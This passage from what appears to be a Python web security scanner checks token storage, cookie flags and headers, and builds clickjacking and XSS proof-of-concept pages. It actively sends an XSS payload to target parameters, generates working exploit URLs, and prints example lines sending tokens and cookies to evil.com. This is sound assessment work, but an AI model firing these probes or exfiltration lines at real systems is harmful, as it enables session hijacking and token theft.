                (r'localStorage\s*\.\s*setItem\s*\(\s*["\']([^"\']*(?:token|access|auth|jwt|session|msal|okta)[^"\']*)["\']',
                 "localStorage", "high"),
                (r'sessionStorage\s*\.\s*setItem\s*\(\s*["\']([^"\']*(?:token|access|auth|jwt|session|msal|okta)[^"\']*)["\']',
                 "sessionStorage", "medium"),
                (r'localStorage\s*\[\s*["\']([^"\']*(?:token|access|auth|jwt|session|msal|okta)[^"\']*)["\']',
                 "localStorage", "high"),
                (r'sessionStorage\s*\[\s*["\']([^"\']*(?:token|access|auth|jwt|session|msal|okta)[^"\']*)["\']',
                 "sessionStorage", "medium"),
            ]

            storage_keys_found = set()
            for pattern, storage_type, severity in storage_patterns:
                matches = re.findall(pattern, scan_text, re.IGNORECASE)
                for key in matches:
                    if key not in storage_keys_found:
                        storage_keys_found.add(key)
                        findings.append({
                            "type": f"insecure_token_storage_{storage_type.lower()}",
                            "severity": severity,
                            "message": (
                                f"Token/auth data stored in {storage_type} (key: '{key}'). "
                                f"{'localStorage is persistent and accessible to any JS on the page — vulnerable to XSS token theft.' if storage_type == 'localStorage' else 'sessionStorage is slightly safer but still XSS-vulnerable.'}"
                            ),
                            "recommendation": (
                                "Use httpOnly cookies for token storage instead of browser storage. "
                                "If browser storage is required, use sessionStorage (not localStorage) "
                                "and implement Content Security Policy (CSP) to mitigate XSS."
                            ),
                            "storage_key": key,
                        })

            # --- 4. Cookie security analysis from response headers ---
            set_cookie_headers = [
                v for k, v in resp_headers.items()
                if k.lower() == "set-cookie"
            ]
            # httpx collapses headers, so also check raw
            cookie_header = resp_headers.get("set-cookie", "")
            if cookie_header:
                set_cookie_headers = [cookie_header]

            for cookie_str in set_cookie_headers:
                cookie_lower = cookie_str.lower()
                # Check auth-related cookies
                auth_cookie_names = ["token", "session", "auth", "jwt", "access", ".aspxauth", "appserviceauth"]
                is_auth_cookie = any(name in cookie_lower for name in auth_cookie_names)
                if is_auth_cookie:
                    issues = []
                    if "httponly" not in cookie_lower:
                        issues.append("missing HttpOnly flag (accessible to JavaScript)")
                    if "secure" not in cookie_lower:
                        issues.append("missing Secure flag (sent over HTTP)")
                    if "samesite" not in cookie_lower:
                        issues.append("missing SameSite attribute (CSRF risk)")
                    if issues:
                        cookie_name = cookie_str.split("=")[0].strip()
                        findings.append({
                            "type": "insecure_auth_cookie",
                            "severity": "high",
                            "message": f"Auth cookie '{cookie_name}' has security issues: {'; '.join(issues)}",
                            "recommendation": "Set HttpOnly, Secure, and SameSite=Lax/Strict on all authentication cookies.",
                            "http_request": {"method": "GET", "url": url},
                            "http_response": {
                                "status_code": response.status_code,
                                "set_cookie": cookie_str,
                                "headers": {k: v for k, v in resp_headers.items()
                                            if k.lower() in ("set-cookie", "server", "x-powered-by")},
                            },
                        })

            # --- 5. Security headers check ---
            headers = resp_headers
            headers_lower = {k.lower(): v for k, v in headers.items()}
            security_headers = {
                "content-security-policy": ("Content-Security-Policy", "high",
                    "Missing CSP header — no protection against XSS and data injection attacks."),
                "x-frame-options": ("X-Frame-Options", "medium",
                    "Missing X-Frame-Options — page may be vulnerable to clickjacking."),
                "x-content-type-options": ("X-Content-Type-Options", "low",
                    "Missing X-Content-Type-Options — browser may MIME-sniff responses."),
                "strict-transport-security": ("Strict-Transport-Security", "medium",
                    "Missing HSTS header — connection may be downgraded to HTTP."),
                "referrer-policy": ("Referrer-Policy", "low",
                    "Missing Referrer-Policy — tokens in URL may leak via Referer header."),
            }

            for header_key, (header_name, severity, message) in security_headers.items():
                if header_key not in headers_lower:
                    finding = {
                        "type": f"missing_security_header_{header_key.replace('-', '_')}",
                        "severity": severity,
                        "message": message,
                        "recommendation": f"Add the {header_name} response header.",
                    }
                    # Attach request/response proof for HIGH severity headers
                    if severity == "high":
                        finding["http_request"] = {"method": "GET", "url": url}
                        finding["http_response"] = {
                            "status_code": response.status_code,
                            "headers": dict(resp_headers),
                        }
                    findings.append(finding)

            # --- 5b. CSP PoC generation (with active reflection probe) ---
            if "content-security-policy" not in headers_lower:
                try:
                    # Active probe: check common parameters for reflected XSS
                    reflected_params = await self._probe_reflected_params(url)
                    csp_poc_name = "xss-csp-poc.html"
                    csp_poc_path = session.scan_dir / csp_poc_name
                    csp_poc_html = self._generate_csp_poc(
                        url, dict(resp_headers), reflected_params
                    )
                    with open(csp_poc_path, "w", encoding="utf-8") as f:
                        f.write(csp_poc_html)
                    for f_item in findings:
                        if f_item.get("type") == "missing_security_header_content_security_policy":
                            f_item["poc_file"] = csp_poc_name
                            if reflected_params:
                                f_item["message"] += (
                                    f" PoC file generated: {csp_poc_name}"
                                    f" — {len(reflected_params)} reflected parameter(s) found!"
                                )
                                f_item["reflected_params"] = reflected_params
                            else:
                                f_item["message"] += f" PoC file generated: {csp_poc_name}"
                            break
                    # If we found actual reflected XSS, add a separate CRITICAL finding
                    for rp in reflected_params:
                        if rp.get("xss_works"):
                            findings.append({
                                "type": "reflected_xss_confirmed",
                                "severity": "critical",
                                "message": (
                                    f"Confirmed reflected XSS via '{rp['param']}' parameter! "
                                    f"The payload is reflected without encoding AND there is no CSP to block execution. "
                                    f"Working exploit URL in PoC file."
                                ),
                                "recommendation": (
                                    "Sanitize/encode all user input reflected in HTML responses. "
                                    "Add Content-Security-Policy header as defense-in-depth."
                                ),
                                "evidence": f"param={rp['param']}, payload reflected unencoded",
                                "poc_file": csp_poc_name,
                                "http_request": {
                                    "method": "GET",
                                    "url": rp.get("xss_url", "")[:500],
                                },
                                "http_response": {
                                    "status_code": rp.get("status_code", 0),
                                    "body_snippet": rp.get("body_snippet", "")[:1000],
                                },
                            })
                    logger.info(f"CSP PoC saved to {csp_poc_path}")
                except Exception as e:
                    logger.debug(f"Failed to generate CSP PoC: {e}")

            # --- 5c. Clickjacking PoC generation ---
            # Generate PoC when BOTH X-Frame-Options AND CSP frame-ancestors are missing
            has_xfo = "x-frame-options" in headers_lower
            csp_value = headers_lower.get("content-security-policy", "")
            has_frame_ancestors = "frame-ancestors" in csp_value.lower() if csp_value else False

            if not has_xfo and not has_frame_ancestors:
                try:
                    poc_filename = "clickjacking-poc.html"
                    poc_path = session.scan_dir / poc_filename
                    poc_html = self._generate_clickjacking_poc(url)
                    with open(poc_path, "w", encoding="utf-8") as f:
                        f.write(poc_html)
                    # Update the X-Frame-Options finding with PoC reference
                    for f_item in findings:
                        if f_item.get("type") == "missing_security_header_x_frame_options":
                            f_item["severity"] = "high"
                            f_item["message"] = (
                                "Missing X-Frame-Options AND no CSP frame-ancestors — "
                                "page is vulnerable to clickjacking. "
                                f"PoC file generated: {poc_filename}"
                            )
                            f_item["poc_file"] = poc_filename
                            break
                    logger.info(f"Clickjacking PoC saved to {poc_path}")
                except Exception as e:
                    logger.debug(f"Failed to generate clickjacking PoC: {e}")

            # --- 6. Inline client_id / tenant_id exposure (info level) ---
            client_ids_found = re.findall(
                r'(?:client[_-]?id|clientId)\s*[=:]\s*["\']([0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12})["\']',
                scan_text, re.IGNORECASE
            )
            if client_ids_found:
                unique_ids = list(set(client_ids_found))
                findings.append({
                    "type": "client_id_exposed_in_page",
                    "severity": "info",
                    "message": f"Client ID(s) found in page source: {', '.join(unique_ids[:3])}. "
                               "Client IDs are public but confirm they are intended to be visible.",
                    "client_ids": unique_ids,
                })

            if findings:
                progress.update_stage(
                    ScanStage.DISCOVERY, 0.75,
                    f"Client-side scan: {len(findings)} findings"
                )

        except Exception as e:
            logger.warning(f"Client-side security scan failed: {e}")
            findings.append({
                "type": "client_side_scan_error",
                "severity": "info",
                "message": f"Could not scan page for client-side issues: {e}",
            })

        return findings

    def _generate_clickjacking_poc(self, target_url: str) -> str:
        """Generate a clickjacking Proof of Concept HTML page."""
        from html import escape
        safe_url = escape(target_url, quote=True)
        return f'''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Clickjacking PoC — {safe_url}</title>
<style>
  * {{ margin: 0; padding: 0; box-sizing: border-box; }}
  body {{ font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
         background: #0f172a; color: #e2e8f0; min-height: 100vh; }}

  .header {{ background: #1e293b; border-bottom: 2px solid #ef4444; padding: 18px 32px; }}
  .header h1 {{ font-size: 20px; color: #f87171; }}
  .header p  {{ font-size: 13px; color: #94a3b8; margin-top: 4px; }}

  /* ── Controls bar ── */
  .controls {{ display: flex; gap: 12px; flex-wrap: wrap;
               align-items: center; padding: 14px 32px; background: #1e293b;
               border-bottom: 1px solid #334155; }}
  .controls label {{ font-size: 13px; color: #94a3b8; }}
  .controls input[type=range] {{ width: 140px; accent-color: #3b82f6; }}
  .controls .val {{ font-size: 13px; color: #38bdf8; min-width: 36px; }}
  .btn {{ padding: 7px 18px; border: none; border-radius: 6px; cursor: pointer;
          font-size: 13px; font-weight: 600; transition: filter .15s; }}
  .btn:hover {{ filter: brightness(1.15); }}
  .btn-red   {{ background: #ef4444; color: #fff; }}
  .btn-blue  {{ background: #3b82f6; color: #fff; }}
  .btn-green {{ background: #22c55e; color: #fff; }}
  .btn-amber {{ background: #f59e0b; color: #000; }}

  /* ── Phase indicator ── */
  .phase-bar {{ padding: 10px 32px; font-size: 13px; font-weight: 600; text-align: center; }}
  .phase-bar.phase1 {{ background: #7f1d1d; color: #fca5a5; }}
  .phase-bar.phase2 {{ background: #166534; color: #bbf7d0; }}

  /* ── Demo area ── */
  .demo {{ position: relative; margin: 20px 32px; height: 600px;
           border: 2px solid #334155; border-radius: 8px; overflow: hidden; }}

  /* Decoy layer */
  .decoy {{ position: absolute; z-index: 1; top: 0; left: 0; width: 100%; height: 100%;
            display: flex; flex-direction: column; align-items: center;
            justify-content: center; background: #1e293b; transition: opacity .6s; }}
  .decoy h2 {{ font-size: 28px; margin-bottom: 12px; }}
  .decoy .prize-btn {{ padding: 18px 48px; font-size: 22px; font-weight: 700;
                        border: none; border-radius: 12px; cursor: pointer;
                        background: linear-gradient(135deg, #f59e0b, #ef4444);
                        color: #fff; box-shadow: 0 4px 24px rgba(239,68,68,.4);
                        animation: pulse 1.5s infinite; }}
  @keyframes pulse {{
    0%,100% {{ transform: scale(1); }}
    50%     {{ transform: scale(1.06); }}
  }}
  .decoy .sub {{ margin-top: 14px; color: #64748b; font-size: 13px; }}

  /* Hidden target iframe */
  .target-frame {{ position: absolute; z-index: 2; top: 0; left: 0;
                   width: 100%; height: 100%; border: none;
                   transition: opacity .8s ease; }}

  /* Clickjacked overlay */
  .jacked-overlay {{ display: none; position: absolute; z-index: 5; top: 0; left: 0;
                     width: 100%; height: 100%; background: rgba(127,29,29,.92);
                     flex-direction: column; align-items: center; justify-content: center;
                     text-align: center; padding: 40px; animation: fadeIn .3s ease; }}
  .jacked-overlay.show {{ display: flex; }}
  .jacked-overlay h2 {{ font-size: 36px; color: #fca5a5; margin-bottom: 8px; }}
  .jacked-overlay .icon {{ font-size: 64px; margin-bottom: 16px; }}
  .jacked-overlay p {{ font-size: 15px; color: #fecaca; max-width: 520px; line-height: 1.7; }}
  .jacked-overlay .reveal-btn {{ margin-top: 20px; padding: 12px 32px; font-size: 16px;
                                  font-weight: 700; border: none; border-radius: 8px;
                                  cursor: pointer; background: #fbbf24; color: #1e293b; }}
  @keyframes fadeIn {{ from {{ opacity: 0; }} to {{ opacity: 1; }} }}

  /* Status badge */
  .status {{ position: absolute; top: 12px; right: 16px; z-index: 10;
             padding: 6px 14px; border-radius: 6px; font-size: 12px;
             font-weight: 600; display: none; pointer-events: none; }}
  .status.loaded  {{ display: block; background: #166534; color: #bbf7d0; }}
  .status.blocked {{ display: block; background: #7f1d1d; color: #fca5a5; }}

  /* ── Info panel ── */
  .info {{ margin: 0 32px 32px; padding: 20px; background: #1e293b;
           border-radius: 8px; border-left: 4px solid #f59e0b; }}
  .info h3 {{ color: #fbbf24; margin-bottom: 8px; }}
  .info p, .info li {{ font-size: 13px; line-height: 1.7; color: #cbd5e1; }}
  .info ul {{ padding-left: 20px; margin-bottom: 12px; }}
  .info code {{ background: #334155; padding: 2px 6px; border-radius: 4px;
               font-size: 12px; color: #38bdf8; }}
  .tag {{ display: inline-block; padding: 2px 8px; border-radius: 4px;
          font-size: 11px; font-weight: 600; }}
  .tag-high {{ background: #7f1d1d; color: #fca5a5; }}
</style>
</head>
<body>

<div class="header">
  <h1>Clickjacking Proof of Concept</h1>
  <p>Target: <code>{safe_url}</code></p>
</div>

<!-- Controls -->
<div class="controls">
  <label>Iframe opacity:</label>
  <input type="range" id="opacity" min="0" max="100" value="0">
  <span class="val" id="opVal">0 %</span>
  <button class="btn btn-red"   onclick="setOpacity(0)">Hidden (Attack)</button>
  <button class="btn btn-blue"  onclick="setOpacity(50)">50 %</button>
  <button class="btn btn-green" onclick="setOpacity(100)">Visible</button>
  <span style="flex:1"></span>
  <button class="btn btn-amber" onclick="resetDemo()">Reset Demo</button>
</div>

<!-- Phase indicator -->
<div class="phase-bar phase1" id="phaseBar">
  PHASE 1 — Click the button below. You think you are claiming a prize&hellip;
</div>

<!-- Demo area -->
<div class="demo" id="demoArea">
  <!-- Decoy UI (what victim sees) -->
  <div class="decoy" id="decoy">
    <h2>You Won a Free iPad!</h2>
    <button class="prize-btn" id="prizeBtn">CLAIM YOUR PRIZE</button>
    <p class="sub">Click the button above to claim your reward</p>
  </div>

  <!-- Hidden target iframe -->
  <iframe class="target-frame" id="targetFrame"
          src="{safe_url}"
          style="opacity: 0; pointer-events: none;"
          onload="onFrameLoad()"
          onerror="onFrameError()"></iframe>

  <!-- Clickjacked reveal overlay -->
  <div class="jacked-overlay" id="jackedOverlay">
    <div class="icon">&#9888;&#65039;</div>
    <h2>YOU WERE CLICKJACKED!</h2>
    <p>You thought you clicked &ldquo;Claim Your Prize&rdquo; but your click would have
       hit the <strong>hidden target page</strong> loaded underneath. An attacker can position
       any button or link from the target directly under the decoy.</p>
    <button class="reveal-btn" id="revealBtn">Reveal Hidden Page &rarr;</button>
  </div>

  <!-- Status badge -->
  <div class="status" id="statusBadge"></div>
</div>

<!-- Info panel -->
<div class="info">
  <h3>How This Attack Works</h3>
  <p>The target page is loaded in an invisible <code>&lt;iframe&gt;</code> positioned on top of
     a decoy page. The victim sees only the decoy UI but their clicks pass through to the hidden
     target — performing unintended actions such as approving OAuth consent prompts, changing
     account settings, clicking &ldquo;Allow&rdquo; on permission dialogs, or submitting forms.</p>

  <h3>Why This Target Is Vulnerable</h3>
  <ul>
    <li>Server sends <strong>no</strong> <code>X-Frame-Options</code> header (DENY / SAMEORIGIN)</li>
    <li>Server sends <strong>no</strong> <code>Content-Security-Policy: frame-ancestors</code> directive</li>
    <li>Therefore any website can embed this page in an iframe</li>
  </ul>

  <h3>Remediation</h3>
  <ul>
    <li>Add response header: <code>X-Frame-Options: DENY</code></li>
    <li>Add response header: <code>Content-Security-Policy: frame-ancestors 'self'</code></li>
    <li>Set both for defense-in-depth (older browsers only support X-Frame-Options)</li>
  </ul>

  <h3>References</h3>
  <p>
    <span class="tag tag-high">HIGH</span>&ensp;
    <a href="https://owasp.org/www-community/attacks/Clickjacking" style="color:#38bdf8">OWASP: Clickjacking</a>
    &ensp;|&ensp;
    <a href="https://cwe.mitre.org/data/definitions/1021.html" style="color:#38bdf8">CWE-1021</a>
    &ensp;|&ensp;
    <a href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/X-Frame-Options" style="color:#38bdf8">MDN: X-Frame-Options</a>
  </p>
</div>

<script>
/* ── Elements ── */
const slider   = document.getElementById("opacity");
const valSpan  = document.getElementById("opVal");
const frame    = document.getElementById("targetFrame");
const badge    = document.getElementById("statusBadge");
const decoy    = document.getElementById("decoy");
const overlay  = document.getElementById("jackedOverlay");
const phaseBar = document.getElementById("phaseBar");
const prizeBtn = document.getElementById("prizeBtn");
const revealBtn= document.getElementById("revealBtn");

let frameDidLoad = false;
let demoTriggered = false;

/* ── Opacity slider ── */
function setOpacity(v) {{
  slider.value = v;
  frame.style.opacity = v / 100;
  valSpan.textContent = v + " %";
}}
slider.addEventListener("input", () => setOpacity(slider.value));

/* ── Frame load detection ── */
function onFrameLoad() {{
  frameDidLoad = true;
  badge.className = "status loaded";
  badge.textContent = "iframe loaded — target is frameable";
}}
function onFrameError() {{
  badge.className = "status blocked";
  badge.textContent = "iframe blocked — not vulnerable";
}}
setTimeout(() => {{
  if (!badge.textContent) {{
    try {{ frame.contentWindow.length; frameDidLoad = true; onFrameLoad(); }}
    catch(e) {{ if (e.name === "SecurityError") {{ frameDidLoad = true; onFrameLoad(); }} }}
  }}
}}, 6000);

/* ── Phase 1: Victim clicks the decoy button ── */
prizeBtn.addEventListener("click", function(e) {{
  if (demoTriggered) return;
  demoTriggered = true;

  /* POP ALERT — undeniable proof */
  alert(
    "CLICKJACKED!\\n\\n"
    + "You clicked \\"Claim Your Prize\\" but your click actually landed on "
    + "the HIDDEN page underneath:\\n\\n"
    + "{safe_url}\\n\\n"
    + "The target page has no X-Frame-Options or CSP frame-ancestors header, "
    + "so any attacker site can embed it in an invisible iframe and hijack user clicks.\\n\\n"
    + "Click OK to reveal what was hidden behind the decoy."
  );

  /* After alert: reveal the hidden page */
  decoy.style.opacity = "0";
  decoy.style.pointerEvents = "none";
  frame.style.opacity = "1";
  frame.style.pointerEvents = "auto";
  slider.value = 100;
  valSpan.textContent = "100 %";
  overlay.classList.remove("show");
  phaseBar.className = "phase-bar phase2";
  phaseBar.innerHTML = "CLICKJACKED! This is the real page that was hidden under the decoy. &#x2193;";
}});

/* ── Reveal button (if overlay is shown) ── */
revealBtn.addEventListener("click", function() {{
  decoy.style.opacity = "0";
  decoy.style.pointerEvents = "none";
  frame.style.opacity = "1";
  frame.style.pointerEvents = "auto";
  slider.value = 100;
  valSpan.textContent = "100 %";
  overlay.classList.remove("show");
  phaseBar.innerHTML = "CLICKJACKED! This is the real page that was hidden. &#x2193;";
}});

/* ── Reset ── */
function resetDemo() {{
  demoTriggered = false;
  overlay.classList.remove("show");
  decoy.style.opacity = "1";
  decoy.style.pointerEvents = "auto";
  frame.style.opacity = "0";
  frame.style.pointerEvents = "none";
  slider.value = 0;
  valSpan.textContent = "0 %";
  phaseBar.className = "phase-bar phase1";
  phaseBar.innerHTML = "PHASE 1 — Click the button below. You think you are claiming a prize&hellip;";
}}
</script>

</body>
</html>'''

    async def _probe_reflected_params(self, url: str) -> list:
        """
        Actively probe URL for reflected parameters.

        Sends a unique canary string in common query parameters and checks
        if it appears in the response body. Then tests with actual XSS payload.

        Returns list of dicts:
          [{"param": "q", "reflected": True, "xss_works": True/False,
            "xss_url": "...", "status_code": 200, "body_snippet": "..."}]
        """
        from urllib.parse import urlparse, urlencode, urlunparse, parse_qs
        import random
        import string

        results = []
        canary = "xssprobe" + "".join(random.choices(string.digits, k=6))

        # Common params that apps might reflect in HTML
        test_params = [
            "q", "search", "query", "keyword", "error", "message", "msg",
            "redirect_url", "returnUrl", "return_url", "callback", "next",
            "goto", "url", "path", "ref", "page", "action", "type",
            "errorMessage", "errormessage", "error_description",
        ]

        parsed = urlparse(url)
        existing_params = parse_qs(parsed.query)

        # Also test any existing query params from the URL
        for existing_key in existing_params:
            if existing_key not in test_params:
                test_params.insert(0, existing_key)

        for param in test_params:
            try:
                # Phase 1: canary probe (lightweight alphanumeric string)
                test_qs = urlencode({param: canary})
                probe_url = urlunparse((
                    parsed.scheme, parsed.netloc, parsed.path,
                    parsed.params, test_qs, "",
                ))
                resp = await self.http_client.get(probe_url)
                body = resp.body or ""

                if canary not in body:
                    continue

                # Canary is reflected! Now test actual XSS payload
                xss_payload = f'<img src=x onerror=alert(document.domain)>'
                xss_qs = urlencode({param: xss_payload})
                xss_url = urlunparse((
                    parsed.scheme, parsed.netloc, parsed.path,
                    parsed.params, xss_qs, "",
                ))
                xss_resp = await self.http_client.get(xss_url)
                xss_body = xss_resp.body or ""

                # Check if the XSS payload is reflected WITHOUT encoding
                xss_works = (
                    xss_payload in xss_body
                    or '<img src=x onerror=' in xss_body
                    or 'onerror=alert(' in xss_body
                )

                # Find the snippet around the reflection
                snippet = ""
                idx = xss_body.find("onerror=alert(") if xss_works else xss_body.find(canary)
                if idx >= 0:
                    start = max(0, idx - 80)
                    end = min(len(xss_body), idx + 120)
                    snippet = xss_body[start:end]

                result = {
                    "param": param,
                    "reflected": True,
                    "xss_works": xss_works,
                    "canary_url": probe_url,
                    "xss_url": xss_url if xss_works else "",
                    "status_code": xss_resp.status_code if xss_works else resp.status_code,
                    "body_snippet": snippet,
                }
                results.append(result)
                logger.info(
                    f"Reflected param '{param}' on {url} "
                    f"(XSS {'CONFIRMED' if xss_works else 'reflected but encoded'})"
                )

                # Stop after finding 5 reflected params (enough for PoC)
                if len(results) >= 5:
                    break

            except Exception as e:
                logger.debug(f"Reflection probe failed for param '{param}': {e}")
                continue

        return results

    def _generate_csp_poc(self, target_url: str, response_headers: dict = None,
                          reflected_params: list = None) -> str:
        """Generate a CSP PoC with real HTTP evidence and reflected param probes."""
        from html import escape

        safe_url = escape(target_url, quote=True)
        headers = response_headers or {}
        reflected = reflected_params or []
        has_xss = any(r.get("xss_works") for r in reflected)
        has_reflection = len(reflected) > 0

        # Build the raw headers display
        headers_lines = ""
        for hname, hval in sorted(headers.items()):
            safe_hname = escape(hname)
            safe_hval = escape(str(hval)[:200])
            headers_lines += f"  {safe_hname}: {safe_hval}\n"
        if not headers_lines:
            headers_lines = "  (headers not captured)"

        # Build reflected params section
        reflected_rows = ""
        xss_exploit_urls = []
        for rp in reflected:
            param = escape(rp.get("param", ""))
            xss_ok = rp.get("xss_works", False)
            xss_url = rp.get("xss_url", "")
            snippet = escape(rp.get("body_snippet", "")[:300])
            status = "CONFIRMED XSS" if xss_ok else "Reflected (encoded)"
            status_class = "xss-confirmed" if xss_ok else "xss-reflected"
            reflected_rows += (
                f'    <tr class="{status_class}">'
                f'<td><code>?{param}=</code></td>'
                f'<td><strong>{status}</strong></td>'
                f'<td style="font-size:11px;"><code>{snippet}</code></td></tr>\n'
            )
            if xss_ok and xss_url:
                xss_exploit_urls.append({"param": param, "url": xss_url})

        # Build the severity banner
        if has_xss:
            banner_class = "banner-critical"
            banner_icon = "CRITICAL"
            banner_text = f"CONFIRMED REFLECTED XSS — {len([r for r in reflected if r.get('xss_works')])} working exploit(s) found + No CSP defense"
        elif has_reflection:
            banner_class = "banner-high"
            banner_icon = "HIGH"
            banner_text = f"{len(reflected)} reflected parameter(s) found — encoding present but NO CSP defense-in-depth"
        else:
            banner_class = "banner-high"
            banner_icon = "HIGH"
            banner_text = "No Content-Security-Policy header — zero browser-side XSS defense"

        # Build exploit URLs JS array for the button
        exploit_js_arr = "[]"
        if xss_exploit_urls:
            items = []
            for x in xss_exploit_urls:
                safe_p = x["param"].replace("'", "\\'")
                safe_u = x["url"].replace("'", "\\'").replace("\\", "\\\\")
                items.append(f'{{"param":"{safe_p}","url":"{safe_u}"}}')
            exploit_js_arr = "[" + ",".join(items) + "]"

        return f'''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>CSP + XSS PoC — {safe_url}</title>
<style>
  * {{ margin:0; padding:0; box-sizing:border-box; }}
  body {{ font-family: "Segoe UI", Roboto, sans-serif; background:#0f172a; color:#e2e8f0; }}
  .banner {{ padding:16px 32px; font-size:18px; font-weight:700; }}
  .banner-critical {{ background:#7f1d1d; color:#fca5a5; border-bottom:3px solid #ef4444; }}
  .banner-high {{ background:#78350f; color:#fde68a; border-bottom:3px solid #f59e0b; }}
  .banner span {{ font-size:12px; padding:2px 8px; border-radius:4px; margin-right:10px;
                  font-weight:800; vertical-align:middle; }}
  .banner-critical span {{ background:#ef4444; color:#fff; }}
  .banner-high span {{ background:#f59e0b; color:#000; }}
  .meta {{ padding:12px 32px; background:#1e293b; font-size:13px; color:#94a3b8; }}
  .meta code {{ color:#38bdf8; }}
  .box {{ margin:16px 32px; padding:20px; background:#1e293b; border-radius:8px; }}
  .box h3 {{ color:#fbbf24; margin-bottom:10px; font-size:15px; }}
  .box p, .box li {{ font-size:13px; line-height:1.7; color:#cbd5e1; }}
  .box pre {{ background:#0f172a; border:1px solid #334155; border-radius:6px;
              padding:12px; margin:8px 0; font-size:12px; color:#38bdf8;
              overflow-x:auto; white-space:pre-wrap; word-break:break-all; }}
  .box code {{ background:#334155; padding:1px 5px; border-radius:3px; font-size:12px; color:#38bdf8; }}
  table {{ width:100%; border-collapse:collapse; margin:8px 0; }}
  th {{ text-align:left; padding:6px 10px; background:#0f172a; color:#94a3b8;
       font-size:11px; border:1px solid #334155; }}
  td {{ padding:6px 10px; font-size:12px; color:#e2e8f0; border:1px solid #334155;
       word-break:break-all; }}
  .xss-confirmed {{ background:#7f1d1d44; }}
  .xss-confirmed td {{ color:#fca5a5; }}
  .xss-reflected {{ background:#78350f33; }}
  .action {{ margin:16px 32px; padding:24px; background:#1e293b; border:2px solid #ef4444;
             border-radius:8px; text-align:center; }}
  .action h3 {{ color:#f87171; margin-bottom:14px; }}
  .btn {{ padding:14px 32px; border:none; border-radius:8px; cursor:pointer;
          font-size:15px; font-weight:700; margin:6px; }}
  .btn:hover {{ filter:brightness(1.15); }}
  .btn-red {{ background:#ef4444; color:#fff; }}
  .btn-green {{ background:#22c55e; color:#000; }}
  .btn-amber {{ background:#f59e0b; color:#000; }}
  .highlight {{ background:#fbbf2422; border-left:4px solid #f59e0b; padding:2px 0; }}
  .missing {{ color:#ef4444; font-weight:700; }}
</style>
</head>
<body>

<div class="banner {banner_class}">
  <span>{banner_icon}</span> {banner_text}
</div>
<div class="meta">
  Target: <code>{safe_url}</code> &ensp;|&ensp;
  Scanned: {escape(str(__import__("datetime").datetime.utcnow().strftime("%Y-%m-%d %H:%M UTC")))}
</div>

<!-- SECTION 1: Raw HTTP Evidence -->
<div class="box">
  <h3>1. HTTP Evidence — Response Headers</h3>
  <p>Actual response headers from <code>GET {safe_url}</code>:</p>
  <pre>{headers_lines}</pre>
  <p class="highlight" style="padding:8px 12px;margin-top:8px;">
    <span class="missing">Content-Security-Policy: MISSING</span> —
    The server does not send any CSP header. The browser has <strong>zero restrictions</strong>
    on what scripts can execute on this page.
  </p>
</div>

<!-- SECTION 2: Active Reflection Probe Results -->
<div class="box">
  <h3>2. Active Reflection Probe — {len(reflected)} Reflected out of 20+ Parameters Tested</h3>
''' + (f'''
  <p>The scanner sent a unique canary string in common query parameters and checked
     if it appeared in the response body. {'<strong style="color:#ef4444;">'
     + str(len([r for r in reflected if r.get("xss_works")])) + ' parameter(s) reflect XSS payloads WITHOUT encoding!</strong>'
     if has_xss else '<strong>' + str(len(reflected)) + ' parameter(s) reflect input</strong> (server encodes output — but NO CSP as fallback).'
     if has_reflection else 'No reflected parameters found in common query params. Server may still be vulnerable via POST forms, path segments, or other injection points.'}</p>
  <table>
    <tr><th>Parameter</th><th>Status</th><th>Response Snippet</th></tr>
{reflected_rows if reflected_rows else '    <tr><td colspan="3" style="color:#94a3b8;">No reflections detected in tested parameters (q, search, query, error, message, redirect_url, returnUrl, callback, next, ...)</td></tr>'}
  </table>
</div>
''' if True else '') + (f'''
<!-- SECTION 3: Working Exploit URLs (only if XSS confirmed) -->
<div class="box" style="border:2px solid #ef4444;">
  <h3 style="color:#ef4444;">3. WORKING EXPLOIT URLs</h3>
  <p style="color:#fca5a5;">These URLs trigger JavaScript execution on the target. Open them in a browser
     to see the alert() popup — proof of XSS:</p>
  <table>
    <tr><th>Parameter</th><th>Exploit URL (click to test)</th></tr>
''' + ''.join(f'    <tr class="xss-confirmed"><td><code>{escape(x["param"])}</code></td>'
              f'<td><a href="{escape(x["url"], quote=True)}" target="_blank" '
              f'style="color:#fca5a5;word-break:break-all;">{escape(x["url"][:200], quote=True)}</a></td></tr>\n'
              for x in xss_exploit_urls) + '''
  </table>
</div>
''' if has_xss else '''
<div class="box">
  <h3>3. Exploitation Risk</h3>
  <p>No confirmed reflected XSS in tested parameters. However, without CSP:</p>
  <ul style="padding-left:20px;margin:8px 0;">
    <li>Any future XSS bug (reflected, stored, or DOM-based) will execute with <strong>zero browser defense</strong></li>
    <li>Third-party scripts can be injected from any domain</li>
    <li>Inline event handlers (onclick, onerror, etc.) execute freely</li>
  </ul>
</div>
''') + f'''

<!-- SECTION 4: Interactive Demo -->
<div class="action">
  <h3>Interactive PoC — Click to Demonstrate</h3>
''' + (f'''
  <p style="color:#94a3b8;font-size:13px;margin-bottom:14px;">
    Open the working exploit URL in your browser, or click below to see what the attack does:
  </p>
  <button class="btn btn-red" id="btnExploit">
    Open XSS Exploit in New Tab
  </button>
''' if has_xss else f'''
  <p style="color:#94a3b8;font-size:13px;margin-bottom:14px;">
    This page itself has no CSP — the script below executes freely, proving the concept:
  </p>
  <button class="btn btn-red" id="btnExploit" style="display:none;">hidden</button>
''') + f'''
  <button class="btn btn-amber" id="btnFetch">
    Fetch Target Headers Live
  </button>
</div>

<!-- SECTION 5: Impact & Remediation -->
<div class="box">
  <h3>4. Impact Without CSP</h3>
  <p>If ANY injection point exists (now or in the future), an attacker can:</p>
  <ol style="padding-left:20px;margin:8px 0;">
    <li><strong>Steal tokens:</strong> <code>fetch('https://evil.com/?t='+localStorage.getItem('msal.idtoken'))</code></li>
    <li><strong>Hijack session:</strong> <code>new Image().src='https://evil.com/?c='+document.cookie</code></li>
    <li><strong>Phish users:</strong> Replace page content with fake login form</li>
    <li><strong>Keylog:</strong> Capture every keystroke and exfiltrate</li>
  </ol>
  <p style="margin-top:8px;">All blocked by: <code>Content-Security-Policy: default-src 'self'; script-src 'self'</code></p>
</div>

<div class="box">
  <h3>5. Remediation</h3>
  <ul style="padding-left:20px;">
